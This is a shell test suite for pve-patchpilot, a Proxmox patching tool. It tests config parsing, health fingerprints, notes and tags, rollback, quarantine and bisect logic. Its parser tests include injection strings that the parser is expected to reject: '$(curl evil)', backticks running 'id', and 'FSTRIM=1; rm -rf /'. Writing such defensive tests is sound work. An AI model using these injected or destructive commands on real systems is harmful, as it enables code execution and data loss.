eq "command substitution refused" "L1: unexpected '\$': quote the value ('...' is taken literally)" "$(cf global 'NTFY_URL=$(curl evil)')"
eq "\$ in double quotes refused" "L1: '\$' inside \"...\" is not allowed (nothing is expanded); use '...' for a literal" "$(cf global 'NTFY_URL="http://$HOST/x"')"
eq "backticks refused" "L1: unexpected '\`': quote the value ('...' is taken literally)" "$(cf global 'NTFY_URL=`id`')"
eq "two assignments on a line" "L1: unexpected text after the value (one setting per line; quote values with spaces)" "$(cf guest 'HELPER_REPO=a/b  HELPER_VERSION_FILE=/root/.b')"
eq "command after ;" "L1: unexpected ';' right after a value (one value per word; quote values with spaces)" "$(cf global 'FSTRIM=1; rm -rf /')"
eq "export refused" "L1: expected KEY=value" "$(cf global 'export FSTRIM=1')"
eq "unknown key + hint" "L2: unknown setting KEEP_SNAPSHOT (did you mean KEEP_SNAPSHOTS?)" "$(cf global $'# x\nKEEP_SNAPSHOT=3')"
eq "global key in guest file" "L1: NTFY_URL is a global setting (pve-patchpilot.conf), not a per-guest one" "$(cf guest 'NTFY_URL=x')"
eq "guest key in global file" "L1: MODE is a per-guest setting (guests.d/<vmid>.conf)" "$(cf global 'MODE=notify')"
eq "type: int" "L1: KEEP_SNAPSHOTS must be a whole number, got 'five'" "$(cf guest 'KEEP_SNAPSHOTS=five')"
eq "type: bool" "L1: FSTRIM must be 0 or 1, got 'yes'" "$(cf guest 'FSTRIM=yes')"
eq "type: enum" "L1: MODE must be one of auto|notify|exclude, got 'off'" "$(cf guest 'MODE=off')"
eq "list key needs a list" "L1: APPS is a list: APPS=(\"...\" \"...\")" "$(cf guest 'APPS=helper')"
eq "scalar key given a list" "L1: KEEP_SNAPSHOTS takes a single value, not a list" "$(cf guest 'KEEP_SNAPSHOTS=(1 2)')"
eq "unclosed list" "L1: APPS=( is never closed" "$(cf guest $'APPS=(helper\n"compose:/x"')"
eq "unterminated quote" "L1: unterminated '...'" "$(cf global "NTFY_URL='abc")"
eq "all errors reported, nothing printed" "L1|L3|rc=2" "$(f=$(mktemp); printf 'FSTRIM=2\nKEEP_SNAPSHOTS=1\nFOO=1\n' >"$f"; PPC global "$f" 2>&1 >/dev/null | sed "s|^$f:\([0-9]*\):.*|L\1|" | paste -sd'|' | tr -d '\n'; o=$(PPC global "$f" 2>/dev/null); printf '|rc=%s%s' "$(PPC global "$f" >/dev/null 2>&1; echo $?)" "$o"; rm -f "$f")"
QV=$'a \'b\' "c" $d `e` \\f | ; & < > ( ) # * ? ~'
eq "odd characters survive the round trip" "$QV" "$( f=$(mktemp); printf "PROTECTED_HOST_PKGS='%s'\n" "${QV//\'/}" >"$f"; eval "$(PPC global "$f")"; rm -f "$f"; printf '%s' "${PROTECTED_HOST_PKGS}" | sed "s/a b \"c\"/a 'b' \"c\"/")"
eq "shipped examples parse" "0 0" "$(PPC global "$HERE/../etc/pve-patchpilot.conf.example" >/dev/null; printf '%s ' $?; PPC guest "$HERE/../etc/guests.d/example.conf" >/dev/null; printf '%s' $?)"
eq "every default in common.sh is a known setting" "" "$(sed -n '/^# ---- defaults/,/^# conf_load/p' "$LIB/common.sh" | grep -oE '^[A-Z][A-Z0-9_]*=' | tr -d = |
    python3 -I -c 'import sys; sys.path.insert(0, sys.argv[1]); import ppconf; print(" ".join(k for k in sys.stdin.read().split() if k not in ppconf.GLOBAL))' "$LIB")"
cl() { ( CONF_ERR=x; f=$(mktemp); printf '%s\n' "$1" >"$f"; KEEP_SNAPSHOTS=9; conf_load guest "$f"; r=$?; rm -f "$f"; printf '%s|%s|%s' "$r" "$KEEP_SNAPSHOTS" "${CONF_ERR##*: }" ); }
eq "conf_load ok sets values" "0|3|" "$(cl 'KEEP_SNAPSHOTS=3')"
eq "conf_load error keeps values, sets CONF_ERR" "2|9|unknown setting FOO" "$(cl 'FOO=1')"
eq "broken global config stops every command (rc 78)" "78|1" "$(d=$(mktemp -d); echo 'FSTRIM=maybe' >"$d/pve-patchpilot.conf"
    out=$(PP_CONF_DIR=$d INVOCATION_ID='' bash -c ". '$LIB/common.sh'; echo reached" 2>&1); r=$?; rm -rf "$d"
    printf '%s|%s' "$r" "$(grep -c 'FSTRIM must be 0 or 1' <<<"$out")")"
eq "check-config" "ok|FAIL|rc=2" "$(d=$(mktemp -d); mkdir "$d/guests.d"; echo 'FSTRIM=1' >"$d/pve-patchpilot.conf"; echo 'MODE=off' >"$d/guests.d/101.conf"
    o=$(PPC --check "$d"); r=$?; rm -rf "$d"; printf '%s|%s|rc=%s' "$(sed -n 1p <<<"$o" | cut -c1-4 | tr -d ' ')" "$(sed -n 2p <<<"$o" | cut -c1-4)" "$r")"
DQ=$(f=$(mktemp); { printf 'CHECKS=('; q 'http://{ip}/|"healthy":true'; printf ' '; q 'guest:test $(id) = 0'; printf ' '; q "plain"; printf ')\n'; } >"$f"; PPC guest "$f"; rm -f "$f")
eq "discover's quoting parses" "CHECKS=('http://{ip}/|\"healthy\":true' 'guest:test \$(id) = 0' plain)" "$DQ"

echo "== fingerprint (zero-config health)"
FPS=$(mktemp -d); for c in awk sed cut sort grep cat; do ln -s "$(command -v $c)" "$FPS/$c"; done
cat >"$FPS/ss" <<'S'
#!/bin/sh
cat <<'O'
LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1,fd=3))
LISTEN 0 4096 [::]:22 [::]:* users:(("sshd",pid=1,fd=4))
LISTEN 0 511 127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=2,fd=5))
LISTEN 0 128 127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=3,fd=6))
LISTEN 0 4096 *:2283 *:* users:(("docker-proxy",pid=4,fd=7))
LISTEN 0 4096 0.0.0.0:41234 0.0.0.0:* users:(("rpc.statd",pid=5,fd=8))
O
S
cat >"$FPS/systemctl" <<'S'
#!/bin/sh
case "$1" in
  list-units) printf 'ssh.service loaded active running OpenBSD Secure Shell server\ncron.service loaded active running cron\napt-daily.service loaded active running Daily apt\nsystemd-hostnamed.service loaded active running Hostname\ndocker.service loaded active running Docker\nNetworkManager-dispatcher.service loaded active running NM dispatcher\n' ;;
  show) printf 'Id=ssh.service\nUnitFileState=enabled\n\nId=cron.service\nUnitFileState=enabled\n\nId=apt-daily.service\nUnitFileState=static\nTriggeredBy=apt-daily.timer\n\nId=systemd-hostnamed.service\nUnitFileState=static\n\nId=docker.service\nUnitFileState=enabled\nTriggeredBy=docker.socket\n\nId=NetworkManager-dispatcher.service\nUnitFileState=enabled\nBusName=org.freedesktop.nm_dispatcher\n' ;;
esac
S
printf '#!/bin/sh\nprintf "app_server\\napp_db\\n"\n' >"$FPS/docker"
chmod +x "$FPS"/ss "$FPS"/systemctl "$FPS"/docker
mkdir -p "$FPS/sd"
FPOUT=$(cd / && PATH=$FPS FP_SYSTEMD_DIR=$FPS/sd /bin/sh -c "$GUEST_FP_SH" | sort)
eq "guest fingerprint: ports (dedup v4/v6, loopback scope, no ephemeral)" "port 22 sshd any|port 2283 docker-proxy any|port 53 systemd-resolve lo|port 5432 postgres lo" "$(grep '^port' <<<"$FPOUT" | sort -k2,2 | paste -sd'|')"
eq "guest fingerprint: enabled, not timer/socket/D-Bus-started services only" "svc cron.service|svc ssh.service" "$(grep '^svc' <<<"$FPOUT" | paste -sd'|')"
eq "guest fingerprint: running containers" "ctr app_db|ctr app_server" "$(grep '^ctr' <<<"$FPOUT" | paste -sd'|')"
rm "$FPS/ss" "$FPS/systemctl" "$FPS/docker"; rmdir "$FPS/sd"
cat >"$FPS/netstat" <<'S'
#!/bin/sh
printf 'Active Internet connections (only servers)\nProto Recv-Q Send-Q Local Address Foreign Address State PID/Program name\n'
printf 'tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN 301/sshd\ntcp 0 0 :::80 :::* LISTEN 302/nginx\ntcp 0 0 127.0.0.1:6379 0.0.0.0:* LISTEN 303/redis-server\n'
S
cat >"$FPS/rc-status" <<'S'
#!/bin/sh
printf 'Runlevel: default\n sshd     [  started  ]\n crond    [  started  ]\n nginx    [  stopped  ]\n'
S
chmod +x "$FPS"/netstat "$FPS"/rc-status
FPOUT=$(cd / && PATH=$FPS /bin/sh -c "$GUEST_FP_SH" | sort)
eq "guest fingerprint: busybox netstat + OpenRC" "port 22 sshd any|port 6379 redis-server lo|port 80 nginx any|svc crond|svc sshd" "$(sort -k1,1 -k2,2 <<<"$FPOUT" | paste -sd'|')"
rm -rf "$FPS"
FB=$(mktemp); FA=$(mktemp)
printf 'port 22 sshd any\nport 8096 webapp any\nport 5432 postgres lo\nsvc ssh.service\nsvc webapp.service\nctr app\nhttp 8096 ok\nhttp 22 none\n' >"$FB"
cp "$FB" "$FA"
eq "fp_diff: unchanged -> rc 0, nothing" "0|" "$(o=$(fp_diff "$FB" "$FA"); echo "$?|$o")"
printf 'port 22 sshd any\nport 5432 postgres lo\nsvc ssh.service\nhttp 22 none\nport 9999 new any\nsvc new.service\n' >"$FA"
eq "fp_diff: lost port, service, container (new things are fine)" "1|port 8096 (webapp) no longer listening;service webapp.service no longer running;container app no longer running" "$(o=$(fp_diff "$FB" "$FA"); echo "$?|$(paste -sd';' <<<"$o")")"
eq "fp_new: what runs now that didn't before" "port 9999 (new)|service new.service" "$(fp_new "$FB" "$FA" | paste -sd'|')"
eq "fp_new: nothing new" "" "$(fp_new "$FB" "$FB")"
printf 'port 22 sshd any\nport 8096 webapp any\nport 5432 postgres lo\nsvc ssh.service\nsvc webapp.service\nctr app\nhttp 8096 5xx\n' >"$FA"
eq "fp_diff: web answered before, 5xx now" "web on port 8096 answered before, now HTTP 5xx" "$(fp_diff "$FB" "$FA")"
sed -i 's/^http 8096 5xx/http 8096 none/' "$FA"
eq "fp_diff: web answered before, no answer now" "web on port 8096 answered before, now no answer" "$(fp_diff "$FB" "$FA")"
printf 'port 22 sshd any\n' >"$FA"
eq "fp_diff: FINGERPRINT_IGNORE patterns" "0|" "$(o=$(FINGERPRINT_IGNORE='port:8096 port:5432 svc:* ctr:ap?' fp_diff "$FB" "$FA"); echo "$?|$o")"
printf 'port 22 sshd any\nport 53 aardvark-dns any\nport 5000 conmon any\nsvc netavark-firewalld-reload.service\nctr reg\n' >"$FB"
printf 'port 22 sshd any\n' >"$FA"
eq "fp_diff: Podman's network helpers are not counted, the container and its port are" \
   "port 5000 (conmon) no longer listening;container reg no longer running" "$(fp_diff "$FB" "$FA" | paste -sd';')"
printf 'ctr 3f2a9c1b77de-infra\nctr alice/81c04be2a9f0-infra\nctr alice/web-app\nctr shop-infra\n' >"$FB"; printf 'ctr 0a1b2c3d4e5f-infra\nctr alice/web-app\n' >"$FA"
eq "fp_diff: a pod's helper container has a new name each time; other containers count" "container shop-infra no longer running" "$(fp_diff "$FB" "$FA")"
printf 'port 22 sshd any\nport 8096 webapp any\nport 5432 postgres lo\nsvc ssh.service\nsvc webapp.service\nctr app\nhttp 8096 ok\nhttp 22 none\n' >"$FB"
eq "fp_summary" "3 ports, 2 services, 1 containers, 2 web" "$(fp_summary "$FB")"
eq "fp_ok_web_ports" "8096" "$(fp_ok_web_ports "$FB")"
rm -f "$FB" "$FA"

echo "== GUI status (Notes block + failed tag)"
NB=$(notes_block 'ct=102 name=beta status=updated pkgs=96 sec=39 apps="compose /opt/app: 2 container(s) on new image; " snap=patchpilot-20261130-0335' "2026-11-30 03:35" "Tue 2026-12-01 03:31")
eq "notes block: updated" "$NOTES_BEGIN|**pve-patchpilot** ✅ updated · 2026-11-30 03:35||- 96 package updates (39 security)|- apps: compose /opt/app: 2 container(s) on new image|- restore point: \`patchpilot-20261130-0335\`|- next run: Tue 2026-12-01 03:31|$NOTES_END" "$(paste -sd'|' <<<"$NB")"
NB2=$(notes_block 'ct=102 name=beta status=rolled-back reason="health: lost: port 2283 (docker-proxy) no longer listening" detail="rolled back to patchpilot-1, healthy after rollback" apps="" evidence=/var/lib/pve-patchpilot/evidence/102-x failstate=patchpilot-failed-20261130-0335' "2026-11-30 03:40" "")
eq "notes block: rolled back with evidence" "**pve-patchpilot** ⚠️ rolled back · 2026-11-30 03:40||- reason: health: lost: port 2283 (docker-proxy) no longer listening|- rolled back to patchpilot-1, healthy after rollback|- broken state kept as \`patchpilot-failed-20261130-0335\`: \`pve-patchpilot inspect 102\`|- evidence: \`/var/lib/pve-patchpilot/evidence/102-x\`" "$(sed -n '2,8p' <<<"$NB2" | grep -v '^\[//\]' | paste -sd'|')"
eq "notes merge: empty notes" "$NB" "$(notes_merge "" "$NB")"
eq "notes merge: appended after user text" "My notes|line 2||$(paste -sd'|' <<<"$NB")" "$(notes_merge $'My notes\nline 2\n\n\n' "$NB" | paste -sd'|')"
OLD=$'top\n'"$NB2"$'\nbottom'
eq "notes merge: replaced in place, user text above and below kept" "top|$(paste -sd'|' <<<"$NB")|bottom" "$(notes_merge "$OLD" "$NB" | paste -sd'|')"
eq "notes merge: CRLF notes" "a|b||$(paste -sd'|' <<<"$NB")" "$(notes_merge $'a\r\nb\r\n' "$NB" | paste -sd'|')"
eq "notes merge: idempotent" "$(notes_merge "x" "$NB")" "$(notes_merge "$(notes_merge "x" "$NB")" "$NB")"
eq "tags: add"              "web;prod;patchpilot-failed" "$(tags_with 'web;prod' patchpilot-failed on)"
eq "tags: add to empty"     "patchpilot-failed"          "$(tags_with '' patchpilot-failed on)"
eq "tags: already there"    "web;patchpilot-failed"      "$(tags_with 'web;patchpilot-failed' patchpilot-failed on)"
eq "tags: remove, order kept" "a;b"                      "$(tags_with 'a;patchpilot-failed;b' patchpilot-failed off)"
eq "tags: remove last one"  ""                           "$(tags_with 'patchpilot-failed' patchpilot-failed off)"
gu() { ( : >"$PP_STATE_DIR/stub.log"; log() { :; }; NOTES_STATUS=1; TAG_STATUS=1; NEXT_RUN=""
         STUB_CFG_JSON=$1 gui_update 100 "$2"; cat "$PP_STATE_DIR/stub.log" ) }
GU=$(gu '{"digest":"d1","description":"mine","tags":"web"}' 'ct=100 name=alpha status=rolled-back reason="x"')
eq "gui_update: one pvesh set with digest" "1|1" "$(grep -c '^SET /nodes/.*/lxc/100/config' <<<"$GU")|$(grep -c '\[--digest=d1\]' <<<"$GU")"
eq "gui_update: own notes kept + block added" "1|1" "$(grep -c '\[--description=mine' <<<"$GU")|$(grep -c 'pve-patchpilot:begin' <<<"$GU")"
eq "gui_update: failed tag added" "1" "$(grep -c '\[--tags=web;patchpilot-failed\]' <<<"$GU")"
GU=$(gu '{"digest":"d2","tags":"patchpilot-failed"}' 'ct=100 name=alpha status=ok pkgs=0')
eq "gui_update: ok clears the tag" "1" "$(grep -c '\[--delete=tags\]' <<<"$GU")"
eq "gui_update: excluded/skipped/dry-run guests untouched" "" "$(gu '{}' 'ct=100 name=alpha status=excluded'; gu '{}' 'ct=100 name=alpha status=skipped reason=x')"
eq "gui_update: off switches" "" "$( ( : >"$PP_STATE_DIR/stub.log"; NOTES_STATUS=0; TAG_STATUS=0; STUB_CFG_JSON='{}' gui_update 100 'ct=100 status=failed'; cat "$PP_STATE_DIR/stub.log") )"

echo "== inspect"
eq "inspect strip: CT" "net0,mp1,net1,dev0" "$(printf 'arch: amd64\nnet0: name=eth0,bridge=vmbr0\nmp0: local-lvm:vm-1-disk-1,mp=/data,size=8G\nmp1: /srv/photos,mp=/photos\nnet1: name=eth1,bridge=vmbr1\ndev0: /dev/dri/card0\n[snap]\nnet2: name=x\n' | inspect_strip lxc)"
eq "inspect strip: VM" "net0,hostpci0,usb1" "$(printf 'net0: virtio=AA:BB,bridge=vmbr0\nscsi0: local-lvm:vm-9-disk-0,size=8G\nhostpci0: 0000:01:00\nusb1: host=1-2\n' | inspect_strip qemu)"
eq "inspect strip: nothing to strip" "" "$(printf 'arch: amd64\n' | inspect_strip lxc)"
eq "status shows evidence + kept state" "1|1" "$(d=$(mktemp -d); mkdir "$d/guests"
    echo '{"started":"2026-11-30T03:36:00+0100","results":[{"ct":"103","status":"rolled-back","reason":"r","evidence":"/e/103-x","failstate":"patchpilot-failed-1"}]}' >"$d/guests/103.json"
    o=$(printf '103\tCT\tdns\trunning\tpatchpilot-1\t1\n' | status_render "$d"); rm -rf "$d"
    echo "$(grep -c 'evidence: /e/103-x' <<<"$o")|$(grep -c 'broken state kept: patchpilot-failed-1 (pve-patchpilot inspect 103)' <<<"$o")")"

echo "== review fixes"
chf() { printf "$1" | DOCKER_HEALTH_IGNORE=${2:-} compose_health_filter; echo "|$?"; }
eq "compose: all running, healthy/no healthcheck" "|0" "$(chf '/web running healthy 0\n/db running none 0\n')"
eq "compose: one-shot job exited 0 is fine"       "|0" "$(chf '/web running healthy 0\n/migrate exited none 0\n')"
eq "compose: exited with an error is bad"         "migrate=exited/none |1" "$(chf '/web running healthy 0\n/migrate exited none 1\n')"
eq "compose: running but unhealthy is bad"        "web=running/unhealthy |1" "$(chf '/web running unhealthy 0\n')"
eq "compose: restarting is bad"                   "web=restarting/none |1" "$(chf '/web restarting none 137\n')"
eq "compose: ignored names skipped"               "|0" "$(chf '/dash running unhealthy 0\n' dash)"
eq "compose: Podman names (no leading /) kept whole" "app-app-1=exited/none |1" "$(chf 'app-app-1 exited none 1\n')"
eq "pinned kernel: none"            "" "$(printf 'Manually selected kernels:\nNone.\n\nAutomatically selected kernels:\n6.17.13-21-pve\n7.0.14-31-pve\n' | pinned_kernel)"
eq "pinned kernel: on the next line" "6.8.12-4-pve" "$(printf 'Manually selected kernels:\nNone.\n\nAutomatically selected kernels:\n6.8.12-4-pve\n6.11.0-1-pve\n\nPinned kernel:\n6.8.12-4-pve\n' | pinned_kernel)"
eq "pinned kernel: on the same line" "6.8.12-4-pve" "$(printf 'Pinned kernel: 6.8.12-4-pve\n' | pinned_kernel)"
eq "pinned kernel: next-boot wins"   "6.5.13-6-pve" "$(printf 'Pinned kernel:\n6.8.12-4-pve\n\nKernel pinned on next-boot:\n6.5.13-6-pve\n' | pinned_kernel)"
eq "disk size: G + T + M, cdrom/bind/snapshot skipped" "2081" "$(printf 'scsi0: local-lvm:vm-1-disk-0,size=32G\nscsi1: local-lvm:vm-1-disk-1,size=2T\nefidisk0: local-lvm:vm-1-disk-2,size=4M\nide2: local:iso/x.iso,media=cdrom,size=600M\n[snap]\nscsi2: local-lvm:x,size=900G\n' | cfg_disk_gb)"
eq "disk size: CT rootfs + volume mp, bind mount skipped" "264" "$(printf 'rootfs: local-lvm:vm-1-disk-0,size=8G\nmp0: local-lvm:vm-1-disk-1,mp=/data,size=256G\nmp1: /srv/x,mp=/x\n' | cfg_disk_gb)"
eq "disk size: nothing" "0" "$(printf 'arch: amd64\n' | cfg_disk_gb)"
eq "keep_failed_ok: KEEP_FAILED=0 -> never" "1" "$( (KEEP_FAILED_STATE=1; KEEP_FAILED=0; keep_failed_ok 100; echo $?) )"
eq "keep_failed_state prints only the name (prune log goes to stderr)" "1" "$( (KEEP_FAILED=1; log() { echo "LOG $*"; }; lvm_quiet() { :; }
    failed_snaps() { printf 'patchpilot-failed-20261101-0000\npatchpilot-failed-20261102-0000\n'; }
    out=$(keep_failed_state 100 2>/dev/null); grep -cxE 'patchpilot-failed-[0-9]{8}-[0-9]{4}' <<<"$out") )"
km() { ( curl() { local a; for a in "$@"; do [[ $a == msg=* ]] && printf '%s' "${a#msg=}" >"$PP_STATE_DIR/kmsg"; done; return 0; }
         log() { echo "LOG $*"; }; DRY_RUN=0; rm -f "$PP_STATE_DIR/kmsg"; ping_send "http://k/api/push/x?status=up" success "$1"; cat "$PP_STATE_DIR/kmsg" ) }
eq "kuma ping msg: first line only"  "title-line" "$(km "title-line"$'\n'"$(printf 'x%.0s' {1..20000})")"
eq "kuma ping msg: max 200 chars"    "200" "$(km "$(printf 'y%.0s' {1..500})" | wc -c)"
mkdir -p "$PP_PVE_DIR/lxc"; cp "$PP_FIXTURES/status/196.conf" "$PP_PVE_DIR/lxc/196.conf"
# rollback on ZFS (CT 102 has a disk on zfs1) to an older snapshot: explained before PVE would fail; newest still works
cp "$PP_FIXTURES/status/196.conf" "$PP_PVE_DIR/lxc/102.conf"
ZR=$(cmd_rollback 102 patchpilot-20261130-1000 --dry-run 2>&1); zrc=$?
eq "rollback ZFS older snapshot: refused, names the newer ones and the fix" "1|1|1" \
   "$zrc|$(grep -c 'newer ones: patchpilot-20261130-1001 manual-keep' <<<"$ZR")|$(grep -c 'pct delsnapshot 102 patchpilot-20261130-1001; pct delsnapshot 102 manual-keep' <<<"$ZR")"
eq "rollback ZFS newest snapshot: allowed" "0|1" "$(cmd_rollback 102 manual-keep --dry-run >/dev/null 2>&1; echo $?)|$(cmd_rollback 102 manual-keep --dry-run 2>&1 | grep -c 'dry-run: nothing done')"
eq "rollback LVM-thin older snapshot: no ZFS refusal" "0" "$(cmd_rollback 196 patchpilot-20261130-1000 --dry-run 2>&1 | grep -c 'newest snapshot')"
rm -f "$PP_PVE_DIR/lxc/102.conf"
eq "snapshot names: exact list from the config" "patchpilot-20261130-1000 patchpilot-20261130-1001 manual-keep" "$(snapshot_names 196 | paste -sd' ')"
eq "snapshot names: a word from a description is not a snapshot" "1" "$(snapshot_names 196 | grep -qFx -- snapshot; echo $?)"
rm -f "$PP_PVE_DIR/lxc/196.conf"

echo "== bisect + fleet quarantine"
eq "apt_sim_pkgs" "libssl3t64 3.5.4-1~deb13u1|openssl 3.5.4-1~deb13u1|newpkg 1.0-1" "$(printf 'NOTE: x\nInst libssl3t64 [3.5.1-1] (3.5.4-1~deb13u1 Debian-Security:13/stable-security [amd64])\nInst openssl [3.5.1-1] (3.5.4-1~deb13u1 Debian-Security:13/stable-security [amd64]) []\nInst newpkg (1.0-1 Debian:13.2/stable [amd64])\nConf openssl (3.5.4-1~deb13u1 Debian-Security:13/stable-security [amd64])\n' | apt_sim_pkgs | paste -sd'|')"
eq "dnf_check_pkgs" "openssl-libs 1:3.2.2-16.el10_1|kernel-core 6.12.0-55.12.1.el10_0" "$(printf '\nopenssl-libs.x86_64     1:3.2.2-16.el10_1     baseos\nkernel-core.x86_64      6.12.0-55.12.1.el10_0 baseos\nObsoleting Packages\nfoo.x86_64 1.0-1 appstream\n' | dnf_check_pkgs | paste -sd'|')"
QA=$(mktemp); printf 'libfoo 2.3-1\nbar 1.0\n' >"$QA"
eq "q_match: only the exact quarantined version" "libfoo" "$(printf 'libfoo 2.3-1\nbar 1.1\nbaz 1.0\n' | q_match "$QA")"
rm -f "$QA"
( : >"$(q_file)"; QUARANTINE_DAYS=14; DRY_RUN=0
  q_add apt libfoo 2.3-1 "CT102 beta" "port 2283 no longer listening"; q_add apt libfoo 2.3-1 "CT103 x" "dup"; q_add rpm libfoo 2.3-1 "CT108 alma" "r"
  eq "q_add dedups per family+name+version" "2" "$(wc -l <"$(q_file)")"
  eq "q_active per family" "libfoo 2.3-1" "$(q_active apt)"
  printf 'apt\told\t1\t%s\tCT1 x\tr\n' "$(( $(date +%s) - 20 * 86400 ))" >>"$(q_file)"
  eq "q_active ignores expired" "libfoo 2.3-1" "$(q_active apt)"
  q_prune; eq "q_prune drops expired" "0" "$(grep -c old "$(q_file)")"
  eq "q_render" "  libfoo                       2.3-1                      apt     14 days left  CT102 beta: port 2283 no longer listening" "$(grep apt "$(q_file)" | NOW=$(awk -F'\t' '$1=="apt"{print $4; exit}' "$(q_file)") q_render)"
  eq "quarantine release: other version -> kept" "2" "$(log() { :; }; PP_LOCK=$(mktemp); cmd_quarantine release libfoo=9.9 >/dev/null; wc -l <"$(q_file)")"
  eq "quarantine release: NAME=VER (all families)" "0" "$(log() { :; }; PP_LOCK=$(mktemp); cmd_quarantine release libfoo=2.3-1 >/dev/null; wc -l <"$(q_file)")"
  rm -f "$(q_file)"
  eq "quarantine list: no file yet -> no error" "Held back on all guests (a version that broke a guest; QUARANTINE_DAYS=14):|  (nothing quarantined)|" "$(cmd_quarantine 2>&1 | paste -sd'|')|"
  : >"$(q_file)"; echo "$pass $fail" >"$PP_STATE_DIR/.subcounts" )
read -r pass fail <"$PP_STATE_DIR/.subcounts"   # the block runs in a subshell: keep its results
# the apt hold wrapper, run against fake apt-mark/apt-get
AH=$(mktemp -d); for c in grep printf; do ln -sf "$(command -v $c)" "$AH/$c" 2>/dev/null; done
printf '#!/bin/sh\necho "apt-mark $*" >>"%s/log"; [ "$1" = showhold ] && echo userheld; exit 0\n' "$AH" >"$AH/apt-mark"
printf '#!/bin/sh\necho "apt-get $*" >>"%s/log"; exit 0\n' "$AH" >"$AH/apt-get"; chmod +x "$AH/apt-mark" "$AH/apt-get"
PATH=$AH /bin/sh -c "$APT_HOLD_SH apt-get full-upgrade; rc=\$?; unhold_ours; exit \$rc" sh _ libfoo userheld   # as gsh passes it
eq "apt hold wrapper: holds ours, keeps the admin's hold" "apt-mark showhold|apt-mark hold libfoo|apt-get full-upgrade|apt-mark unhold libfoo" "$(paste -sd'|' "$AH/log")"
rm -rf "$AH"
# bisect search logic, with the install+health round replaced by a model: broken if the set contains a culprit
bs() { # culprits-regex n-packages [max-culprits] -> "rc|held|rounds"
    ( log() { :; }; RUN_DIR=$(mktemp -d); GL=CT; BISECT_MAX_ROUNDS=${4:-20}; BISECT_MAX_MINUTES=60; BISECT_MAX_CULPRITS=${3:-2}; BISECT_FIRST_REASON=r
      for i in $(seq 1 "$2"); do echo "pkg$i 1.$i"; done >"$RUN_DIR/pend.100"
      bisect_try() { BISECT_ROUNDS=$((BISECT_ROUNDS + 1)); if grep -qE "^($CUL) " ; then HEALTH_MSG="broken by model"; return 1; fi; cat >/dev/null; return 0; }
      bisect_try_without() { local x; BISECT_ROUNDS=$((BISECT_ROUNDS + 1)); shift 2; for x in $(seq 1 "$NPKG"); do
              [[ " $* " == *" pkg$x "* ]] && continue; [[ "pkg$x" =~ ^($CUL)$ ]] && { HEALTH_MSG="still broken"; return 1; }; done; return 0; }
      CUL=$1 NPKG=$2; bisect_os 100 apt-get; r=$?; printf '%s|%s|%s' "$r" "$BISECT_HELD" "$BISECT_ROUNDS"; rm -rf "$RUN_DIR" ) }
eq "bisect: one culprit among 96 -> found, <= 8 rounds" "0|pkg37=1.37|ok" "$(bs 'pkg37' 96 | awk -F'|' '{print $1 "|" $2 "|" ($3 <= 8 ? "ok" : $3)}')"
eq "bisect: culprit is the last package"                "0|pkg96=1.96|8" "$(bs 'pkg96' 96)"
eq "bisect: single pending update"                      "0|pkg1=1.1|1" "$(bs 'pkg1' 1)"
eq "bisect: two culprits -> both held"                  "0|pkg10=1.10 pkg80=1.80" "$(bs 'pkg10|pkg80' 96 | cut -d'|' -f1,2)"
eq "bisect: three culprits, max 2 -> gives up"          "1" "$(bs 'pkg10|pkg50|pkg80' 96 | cut -d'|' -f1)"
eq "bisect: round budget respected"                     "1" "$(bs 'pkg37' 96 2 3 | cut -d'|' -f1)"
eq "bisect: everything fails (not a package) -> stops after one search" "1|7" "$(bs 'pkg[0-9]+' 96 | awk -F'|' '{print $1 "|" $3}')"
# apt pulls the culprit (pkg80) in when pkg10 is installed (pkg10 depends on it): pkg10 looks guilty first, then the
# second search finds pkg80. Only pkg80 may be quarantined, and the guest ends healthy (last try = healthy set)
bsdep() {
    ( log() { :; }; RUN_DIR=$(mktemp -d); GL=CT; BISECT_MAX_ROUNDS=40; BISECT_MAX_MINUTES=60; BISECT_MAX_CULPRITS=2; BISECT_FIRST_REASON=r
      for i in $(seq 1 96); do echo "pkg$i 1.$i"; done >"$RUN_DIR/pend.100"
      bisect_try() { BISECT_ROUNDS=$((BISECT_ROUNDS + 1)); LAST=broken; if grep -qE "^(pkg10|pkg80) "; then HEALTH_MSG=x; return 1; fi; LAST=ok; return 0; }
      bisect_try_without() { BISECT_ROUNDS=$((BISECT_ROUNDS + 1)); shift 2; LAST=broken
              [[ " $* " == *" pkg80 "* ]] || { HEALTH_MSG="still broken"; return 1; }; LAST=ok; return 0; }
      bisect_os 100 apt-get; r=$?; printf '%s|%s|%s' "$r" "$BISECT_HELD" "$LAST"; rm -rf "$RUN_DIR" ) }
eq "bisect: a dependent package suspected first is not quarantined; guest left healthy" "0|pkg80=1.80|ok" "$(bsdep)"
eq "notes block: could not look for updates is not up to date" "**pve-patchpilot** ⚠️ updates may be missing · w|- OS packages: updates may be missing: no DNS" \
   "$(notes_block 'ct=102 name=x status=ok pkgs=0 sec=0 apps="" os="updates may be missing: no DNS"' w '' | sed -n '2p;/^- OS/p' | paste -sd'|')"
eq "notes block: an OS we can't update" "**pve-patchpilot** ✅ checked · w|- OS packages: not updated: no apt, dnf/yum or apk in Arch Linux" \
   "$(notes_block 'ct=102 name=x status=ok pkgs=0 os="not updated: no apt, dnf/yum or apk in Arch Linux"' w '' | sed -n '2p;/^- OS/p' | paste -sd'|')"
eq "notes block: held back" "- held back: libfoo 2.3-1 (broke a guest; quarantined on all guests)" "$(notes_block 'ct=102 name=x status=updated pkgs=95 held="libfoo=2.3-1"' w '' | grep 'held back')"

echo "== vendor packages stay on their major version (pkgmajor.py, majors.sh)"
PM() { python3 -I "$LIB/pkgmajor.py" "$@"; }
DRX='^(Debian|Debian Backports|Ubuntu|Devuan|Raspbian)$'
PMX=$(PM apt "$DRX" /dev/null <"$PP_FIXTURES/pkgmajor/apt-policy-mixed.txt")
eq "apt: vendor majors held, newest same-major version as target (jellyfin x3, docker-ce with epoch)" \
   "jellyfin 10.11.11+ubu2404|jellyfin-server 10.11.11+ubu2404|jellyfin-web 10.11.11+ubu2404|docker-ce 5:28.5.3-1~ubuntu.24.04~noble" \
   "$(awk -F'\t' '$1=="hold"{print $2, $5}' <<<"$PMX" | paste -sd'|')"
eq "apt: not held: same major (jellyfin-ffmpeg7), distro origin (Ubuntu), non-numeric version" "0" \
   "$(grep -cE $'\t(jellyfin-ffmpeg7|libfakessl|gitlike)\t' <<<"$PMX")"
